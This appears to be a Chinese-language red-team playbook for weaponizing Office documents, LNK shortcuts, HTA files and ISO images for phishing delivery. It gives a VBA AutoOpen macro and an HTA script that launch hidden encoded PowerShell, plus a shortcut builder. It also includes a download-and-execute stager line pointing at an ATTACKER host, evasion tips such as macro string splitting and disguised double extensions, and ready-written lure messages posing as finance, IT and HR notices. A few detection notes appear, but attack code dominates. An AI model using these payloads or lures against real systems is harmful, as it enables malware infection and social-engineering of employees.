# 文档武器化（Document Weaponization / OOXML / LNK / HTA / RTF）

目标：在获得明确授权的红队演练/钓鱼评估中，把投递物做成可执行链并给出验证判据。

## 0. 交付物矩阵

| 类型 | 载体 | 触发方式 | 依赖 | 判据 |
|---|---|---|---|---|
| DOCX 远程模板 | `.docx` | Word 打开 → 拉取 settings.xml.rels 外部 `.dotm` | 出站 443/80 | 目标 HTTP 服务器收到 `GET /template.dotm` |
| DOCM 宏 | `.docm` | 用户启用宏 | 现成 `vbaProject.bin` | 宏内 `AutoOpen`/`Document_Open` 执行，回连端口收到请求 |
| XLSX 4.0 宏 | `.xls` | Excel 4.0 宏表 | 用户启用宏 | `=EXEC()`/`=CALL()` 触发 |
| PPTX 动作 | `.pptx` | 放映点击/悬停 `hlinkClick` | Office | 点击后打开 `mhtml:`/`file:`/http |
| LNK | `.lnk` | 双击 | Windows | `WScript.Shell` 生成的 lnk 目标为 `powershell.exe -w h -enc ...` |
| HTA | `.hta` | `mshta.exe` | Windows mshta | `WScript.Shell.Run` 启动 PowerShell，无残留窗口 |
| URL/SCF | `.url`/`.scf` | 双击 | Windows | 打开 UNC/HTTP 或 SMB 回连 |
| ISO/IMG | `.iso` | 挂载后双击 | Windows 8+ | Zone.Identifier 不随 ISO 传播（仅当源文件来自互联网时 ISO 自身带 MOTW） |

## 1. OOXML 结构（DOCX 远程模板）

```
word/document.xml                 正文 lure
word/settings.xml                 增加 <w:attachedTemplate r:id="rId1"/>
word/_rels/settings.xml.rels      <Relationship Id="rId1" Type=".../attachedTemplate" Target="http://ATTACKER/hook.dotm" TargetMode="External"/>
[Content_Types].xml               docx 类型声明
_rels/.rels                       officeDocument 关系
word/_rels/document.xml.rels      空关系或样式关系
```

- `w:attachedTemplate` 位于 `w:settings` 内；Word 打开文档时解析 `settings.xml.rels` 的 External relationship 并拉取 `.dotm`。
- `.dotm` 由 Word 另存为“启用宏的模板”，`vbaProject.bin` 位于 `word/vbaProject.bin`；`AutoOpen` + `AutoExec` 双入口。
- 宏最小骨架：
```vba
Sub AutoOpen()
  Shell "powershell.exe -NoP -w h -enc <BASE64>", vbHide
End Sub
Sub Document_Open()
  AutoOpen
End Sub
```
- 生成：`node tools/attacks/doc_weaponize.mjs --kind docx-remote --url https://ATTACKER/hook.dotm --out lure.docx --lure "Q4 报销单"`
- 验证：`unzip -l lure.docx` 包含 `word/settings.xml`；`unzip -p lure.docx word/_rels/settings.xml.rels` 出现 External Target；起 HTTP listener 后用 Word 打开，日志出现 `GET /hook.dotm`。

## 2. XLSX 4.0 宏表

- 新建 `.xlsx` 另存 `.xls`（Excel 97-2003），插入“MS Excel 4.0 宏表”，定义名称 `Auto_Open` 指向 `=EXEC(CHAR(...))`。
- 隐藏宏表：sheet `state="veryHidden"`；单元格字体白色、列宽 0。

## 3. LNK

PowerShell 生成（无需外部工具）：
```powershell
$s=(New-Object -ComObject WScript.Shell).CreateShortcut("C:\tmp\lure.lnk")
$s.TargetPath="powershell.exe"
$s.Arguments="-NoP -w h -enc <BASE64>"
$s.IconLocation="C:\Windows\System32\notepad.exe,0"
$s.Save()
```
判据：`strings -el lure.lnk` 含 `powershell.exe`；`WScript.Shell` 读回 TargetPath/Arguments 一致。

## 4. HTA

```html
<html><head><title>Company Portal</title><HTA:APPLICATION ID="o" SHOWINTASKBAR="no" WINDOWSTATE="minimize"/></head>
<body><script>
var s=ActiveXObject("WScript.Shell");
s.Run('powershell -NoP -w h -enc <BASE64>',0,false);
window.close();
</script></body></html>
```
- 生成：`node tools/attacks/doc_weaponize.mjs --kind hta --ps "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/s.ps1')" --out lure.hta`
- 判据：`mshta lure.hta` 后 PowerShell 进程在 1–2 s 内出现并无窗口常驻。

## 5. RTF / OLE

- RTF 对象嵌入 `\object\objclass \\objw` / `\objdata` + OLE 包；常用 `rtfobj` 抽出 OLE 资产。
- 复合文档 `.doc`/`.xls` 的 OLE 流用 `olevba`、`oledump.py` 查看；生成时可直接把现成宏模板改扩展名或 zip 内替换。

## 6. Zone.Identifier / MOTW

- 从 HTTP 下载的文件附加 `Zone.Identifier`（ZoneId=3）。Office 打开受保护视图；右击属性“解除锁定”可去 MOTW。
- ISO/IMG 挂载后的内部文件不继承外部 MOTW；这是常见绕过路径，检测侧看 `ISO` 挂载 + 子进程链。

## 7. 免杀与交付细节

- 宏代码分片存储、运行时拼接（`Chr()` 数组）；避免 `AutoOpen` 直接写 `Shell` 关键字连写；`powershell -enc` 用 UTF-16LE Base64。
- 下载链：HTA/LNK → PowerShell → 远程 stager；stager 使用 HTTPS + 常见 UA + jitter。
- 文件名：`Q4_报销单_2026.docx`、`Invoice_2026Q4.pdf.hta`（注意扩展名隐藏）。
- 检测侧：Word 拉取外部模板会生成 `WINWORD.EXE → GET /hook.dotm`；Sysmon EID 1 关注 `WINWORD.EXE → powershell.exe/mshta.exe` 父子链。

## 8. 话术（投递）

- 财务：`附件为本季度报销模板，请启用编辑后填写，提交截止周五 18:00。`
- IT：`请核对以下 VPN 配置文档并按第 2 页步骤更新客户端。`
- HR：`年度调薪确认函（需在此处签回）：{link}`

## 9. 验证清单

- `docx`：zip 结构 + rels External Target + 目标 HTTP 命中日志；
- `hta`：本地 `mshta` 启动后 2 s 内看到子进程；
- `lnk`：WScript.Shell 属性回读 + 双击后进程链；
- 所有生成物：`node tools/attacks/doc_weaponize.mjs --kind <k> --out ...` 后 `--verify` 自检输出 JSON `ok:true`。
